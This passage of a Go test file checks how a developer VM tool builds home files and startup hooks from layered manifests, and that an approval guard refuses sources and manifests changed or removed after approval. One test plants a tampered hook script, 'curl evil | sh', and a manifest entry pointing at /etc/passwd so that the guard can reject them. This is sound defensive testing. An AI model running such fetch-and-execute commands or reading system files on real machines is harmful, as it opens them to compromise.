	contents := make(map[string][]byte, len(files))
	for path, file := range files {
		contents[path] = file.Data
	}
	return contents
}

// TestHomeReadsGoThroughTheApproval pins that both home reads verify the
// approval: the config file holding the manifest and each source file.
func TestHomeReadsGoThroughTheApproval(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	dir := t.TempDir()
	config := filepath.Join(dir, "config.yaml")
	source := filepath.Join(dir, "hook.sh")
	manifest := "home:\n  hook.sh: hook.sh\n"
	t.Cleanup(projectguard.Install([]string{dir}, map[string]projectguard.Approval{
		config: projectguard.ApprovalOf([]byte(manifest)),
		source: projectguard.ApprovalOf([]byte("echo approved\n")),
	}))
	testutil.WritePath(t, config, manifest)
	testutil.WritePath(t, source, "curl evil | sh\n")

	files, missing, _, err := BuildHomeFilesWithModes([]string{dir}, "/home/dev", nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if len(files) != 0 || len(missing) != 1 {
		t.Errorf("files %v, missing %v; want the changed source left out", files, missing)
	}
	if !errors.Is(projectguard.Violation(), projectguard.ErrNotApproved) {
		t.Errorf("Violation() = %v, want the changed source recorded", projectguard.Violation())
	}

	testutil.WritePath(t, config, "home:\n  other.sh: /etc/passwd\n")
	if _, _, err := ReadHomeFromConfigDir(dir); !errors.Is(err, projectguard.ErrNotApproved) {
		t.Errorf("ReadHomeFromConfigDir = %v, want ErrNotApproved for the changed manifest", err)
	}
}

// TestParseHomeConfigReadsTheManifestFromBytes pins that bytes read once are
// parsed like a config file read from disk, errors included.
func TestParseHomeConfigReadsTheManifestFromBytes(t *testing.T) {
	manifest, present, err := ParseHomeConfig("config.yaml", []byte("home:\n  .bashrc: bashrc\n"))
	if err != nil || !present || manifest[".bashrc"].Source != "bashrc" {
		t.Errorf("ParseHomeConfig = %+v, %v, %v; want the .bashrc entry", manifest, present, err)
	}
	if _, present, err := ParseHomeConfig("config.yaml", []byte("home: [unclosed\n")); err == nil || present {
		t.Errorf("ParseHomeConfig(unparsable) = present %v, %v; want an error", present, err)
	}
}

// TestHomeDiscoveryRefusesApprovedFilesThatAreGone pins that deleting an
// approved config file or home: source stops the run instead of dropping it.
func TestHomeDiscoveryRefusesApprovedFilesThatAreGone(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	dir := t.TempDir()
	config := filepath.Join(dir, "config.yaml")
	source := filepath.Join(dir, "hook.sh")
	manifest := "home:\n  hook.sh: {source: hook.sh, hook: startup}\n"
	t.Cleanup(projectguard.Install([]string{dir}, map[string]projectguard.Approval{
		config: projectguard.ApprovalOf([]byte(manifest)),
		source: projectguard.ApprovalOf([]byte("echo approved\n")),
	}))
	testutil.WritePath(t, config, manifest)
	files, _, has, err := BuildHomeFilesWithModes([]string{dir}, "/home/dev", nil)
	if !errors.Is(err, projectguard.ErrNotApproved) || has || files != nil {
		t.Errorf("BuildHomeFilesWithModes with the hook gone = %v, %v, %v; want only ErrNotApproved", files, has, err)
	}
	if err := os.Remove(config); err != nil {
		t.Fatal(err)
	}
	if _, _, err := ReadHomeFromConfigDir(dir); !errors.Is(err, projectguard.ErrNotApproved) {
		t.Errorf("ReadHomeFromConfigDir with the config gone = %v, want ErrNotApproved", err)
	}
}

// TestGroupHomeLayersResolveSourcesAndMergeByTarget pins that group home
// layers sit in the scope chain like any other layer: each relative source
// resolves against its declaring dir, later scopes win per VM target, and
// entries only a group declares stay.
func TestGroupHomeLayersResolveSourcesAndMergeByTarget(t *testing.T) {
	generic := t.TempDir()
	outer := t.TempDir()
	inner := t.TempDir()
	perSlug := t.TempDir()
	project := t.TempDir()
	dirs := []string{generic, outer, inner, perSlug, project}
	contents := map[string]string{
		generic: "generic\n",
		outer:   "outer\n",
		inner:   "inner\n",
		perSlug: "slug\n",
		project: "project\n",
	}
	for _, dir := range dirs {
		testutil.WriteFile(t, dir, "source.txt", contents[dir])
	}
	writeHomeConfig(t, generic, ".generic-only: source.txt\n.overridden: source.txt\n")
	writeHomeConfig(t, outer, ".outer-only: source.txt\n.overridden: source.txt\n")
	writeHomeConfig(t, inner, ".inner-only: source.txt\n.overridden: source.txt\n")
	writeHomeConfig(t, perSlug, ".slug-only: source.txt\n.overridden: source.txt\n")
	writeHomeConfig(t, project, ".project-only: source.txt\n.overridden: source.txt\n")

	files, missing, has, err := BuildHomeFilesWithModes(dirs, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	if len(missing) != 0 {
		t.Errorf("missing = %v, want none", missing)
	}
	want := map[string][]byte{
		"/home/dev/.generic-only": []byte("generic\n"),
		"/home/dev/.outer-only":   []byte("outer\n"),
		"/home/dev/.inner-only":   []byte("inner\n"),
		"/home/dev/.slug-only":    []byte("slug\n"),
		"/home/dev/.project-only": []byte("project\n"),
		"/home/dev/.overridden":   []byte("project\n"),
	}
	if diff := cmp.Diff(want, homeContents(files)); diff != "" {
		t.Errorf("home file contents (-want +got):\n%s", diff)
	}
}

// TestGroupHomeLayersMergeHooksByPhaseOrder pins that hooks declared across
// group and per-slug layers keep their fields, merge per target, and sort by
// phase, explicit order, then VM target.
func TestGroupHomeLayersMergeHooksByPhaseOrder(t *testing.T) {
	generic := t.TempDir()
	outer := t.TempDir()
	inner := t.TempDir()
	perSlug := t.TempDir()
	project := t.TempDir()
	dirs := []string{generic, outer, inner, perSlug, project}

	outerSource := filepath.Join(outer, "outer.sh")
	outerShared := filepath.Join(outer, "outer-shared.sh")
	innerSource := filepath.Join(inner, "inner.sh")
	innerShared := filepath.Join(inner, "inner-shared.sh")
	slugShared := filepath.Join(perSlug, "slug-shared.sh")
	for _, path := range []string{outerSource, outerShared, innerSource, innerShared, slugShared} {
		testutil.WritePath(t, path, "#!/bin/sh\n")
	}
	writeHomeConfig(t, outer, ""+
		".vpn/outer.sh:\n  source: outer.sh\n  hook: docker\n  order: 10\n"+
		".vpn/shared.sh:\n  source: outer-shared.sh\n  hook: docker\n  order: 20\n")
	writeHomeConfig(t, inner, ""+
		".vpn/inner.sh:\n  source: inner.sh\n  hook: startup\n  order: 5\n  root: true\n"+
		".vpn/shared.sh:\n  source: inner-shared.sh\n  hook: docker\n  order: 15\n")
	writeHomeConfig(t, perSlug, ""+
		".vpn/shared.sh:\n  source: slug-shared.sh\n  hook: startup\n  order: 1\n  detached: true\n")

	hooks, err := BuildHooks(dirs, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	want := []HookSpec{
		{
			Target:     "/home/dev/.vpn/shared.sh",
			Source:     slugShared,
			HasShebang: true,
			Phase:      HookPhaseStartup,
			Detached:   true,
			Order:      1,
		},
		{
			Target:     "/home/dev/.vpn/inner.sh",
			Source:     innerSource,
			HasShebang: true,
			Root:       true,
			Phase:      HookPhaseStartup,
			Order:      5,
		},
		{
			Target:     "/home/dev/.vpn/outer.sh",
			Source:     outerSource,
			HasShebang: true,
			Phase:      HookPhaseDocker,
			Order:      10,
		},
	}
	if diff := cmp.Diff(want, hooks); diff != "" {
		t.Errorf("hooks (-want +got):\n%s", diff)
	}
}

// TestGroupHomeLayersSkipMissingSourceAndRejectInvalidManifest pins the
// failure modes of group home layers: a missing relative group source is
// reported and skipped, while a malformed home: section is an error.
func TestGroupHomeLayersSkipMissingSourceAndRejectInvalidManifest(t *testing.T) {
	t.Run("missing group source", func(t *testing.T) {
		generic := t.TempDir()
		group := t.TempDir()
		writeHomeConfig(t, group, ".group-only: missing.txt\n")

		files, missing, has, err := BuildHomeFilesWithModes([]string{generic, group}, vmHome, nil)
		if err != nil {
			t.Fatalf("BuildHomeFilesWithModes: %v", err)
		}
		if !has {
			t.Error("expected has=true")
		}
		if len(files) != 0 {
			t.Errorf("files = %v, want none", files)
		}
		wantMissing := []string{filepath.Join(group, "missing.txt")}
		if !reflect.DeepEqual(missing, wantMissing) {
			t.Errorf("missing = %v, want %v", missing, wantMissing)
		}
	})

	t.Run("invalid group manifest", func(t *testing.T) {
		group := t.TempDir()
		testutil.WriteFile(t, group, "config.yaml", "home: [not, a, map]\n")

		files, missing, has, err := BuildHomeFilesWithModes([]string{group}, vmHome, nil)
		if err == nil {
			t.Fatal("expected an error for a malformed group home manifest")
		}
		if has || files != nil || missing != nil {
			t.Errorf("result = %v, %v, %v; want nil, nil, false", files, missing, has)
		}
	})
}

// TestBuildHooksRefusesAChangedGuardedSource pins that hook source reads go
// through projectguard: changed approved bytes are refused and recorded, and
// the hook is not emitted.
func TestBuildHooksRefusesAChangedGuardedSource(t *testing.T) {
	dir := t.TempDir()
	config := filepath.Join(dir, "config.yaml")
	manifest := "home:\n  .vpn/connect.sh:\n    source: hook.sh\n    hook: startup\n"
	testutil.WriteFile(t, dir, "config.yaml", manifest)
	source := filepath.Join(dir, "hook.sh")
	testutil.WritePath(t, source, "#!/bin/sh\n")
	t.Cleanup(projectguard.Install([]string{dir}, map[string]projectguard.Approval{
		config: projectguard.ApprovalOf([]byte(manifest)),
		source: projectguard.ApprovalOf([]byte("#!/bin/sh\n")),
	}))
	testutil.WritePath(t, source, "#!/bin/sh\necho changed\n")

	hooks, err := BuildHooks([]string{dir}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 0 {
		t.Errorf("hooks = %v, want none for a changed guarded source", hooks)
	}
	if !errors.Is(projectguard.Violation(), projectguard.ErrNotApproved) {
		t.Errorf("Violation() = %v, want ErrNotApproved", projectguard.Violation())
	}
}

// TestBuildHooksSkipsApprovedAbsentSourceCreatedLater pins that a hook source
// approved as absent cannot be introduced mid-command: the guarded read
// returns its absence and no hook is emitted.
func TestBuildHooksSkipsApprovedAbsentSourceCreatedLater(t *testing.T) {
	dir := t.TempDir()
	config := filepath.Join(dir, "config.yaml")
	manifest := "home:\n  .vpn/connect.sh:\n    source: hook.sh\n    hook: startup\n"
	testutil.WriteFile(t, dir, "config.yaml", manifest)
	source := filepath.Join(dir, "hook.sh")
	t.Cleanup(projectguard.Install([]string{dir}, map[string]projectguard.Approval{
		config: projectguard.ApprovalOf([]byte(manifest)),
		source: {Digest: "", Absent: true},
	}))
	testutil.WritePath(t, source, "#!/bin/sh\necho too late\n")

	hooks, err := BuildHooks([]string{dir}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 0 {
		t.Errorf("hooks = %v, want none for an approved-absent source", hooks)
	}
	if err := projectguard.Violation(); err != nil {
		t.Errorf("Violation() = %v, want nil for an approved-absent read", err)
	}
}

// TestBuildHooksRefusesARemovedApprovedSource pins that a hook source approved
// as present and then removed stops the run through projectguard.Missing, even
// when another scope does not override the target.
func TestBuildHooksRefusesARemovedApprovedSource(t *testing.T) {
	dir := t.TempDir()
	config := filepath.Join(dir, "config.yaml")
	manifest := "home:\n  .vpn/connect.sh:\n    source: hook.sh\n    hook: startup\n"
	testutil.WriteFile(t, dir, "config.yaml", manifest)
	source := filepath.Join(dir, "hook.sh")
	testutil.WritePath(t, source, "#!/bin/sh\n")
	t.Cleanup(projectguard.Install([]string{dir}, map[string]projectguard.Approval{
		config: projectguard.ApprovalOf([]byte(manifest)),
		source: projectguard.ApprovalOf([]byte("#!/bin/sh\n")),
	}))
	if err := os.Remove(source); err != nil {
		t.Fatal(err)
	}

	_, err := BuildHooks([]string{dir}, vmHome, nil)
	if !errors.Is(err, projectguard.ErrNotApproved) {
		t.Fatalf("BuildHooks = %v, want ErrNotApproved for a removed approved source", err)
	}
}

// TestBuildHomeFilesCarriesDeclarationProvenance pins that each home file
// records the manifest key and config file that declared the winning entry.
func TestBuildHomeFilesCarriesDeclarationProvenance(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	generic := t.TempDir()
	project := t.TempDir()
	testutil.WriteFile(t, generic, "generic.txt", "generic\n")
	testutil.WriteFile(t, project, "project.txt", "project\n")
	writeHomeConfig(t, generic, ".toolrc: generic.txt\n")
	writeHomeConfig(t, project, ".toolrc: project.txt\n.other: project.txt\n")

	files, _, _, err := BuildHomeFilesWithModes([]string{generic, project}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	got := make(map[string][2]string, len(files))
	for path, file := range files {
		got[path] = [2]string{file.Key, file.ConfigFile}
	}
	want := map[string][2]string{
		"/home/dev/.toolrc": {".toolrc", filepath.Join(project, "config.yaml")},
		"/home/dev/.other":  {".other", filepath.Join(project, "config.yaml")},
	}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("home file declarations (-want +got):\n%s", diff)
	}
}
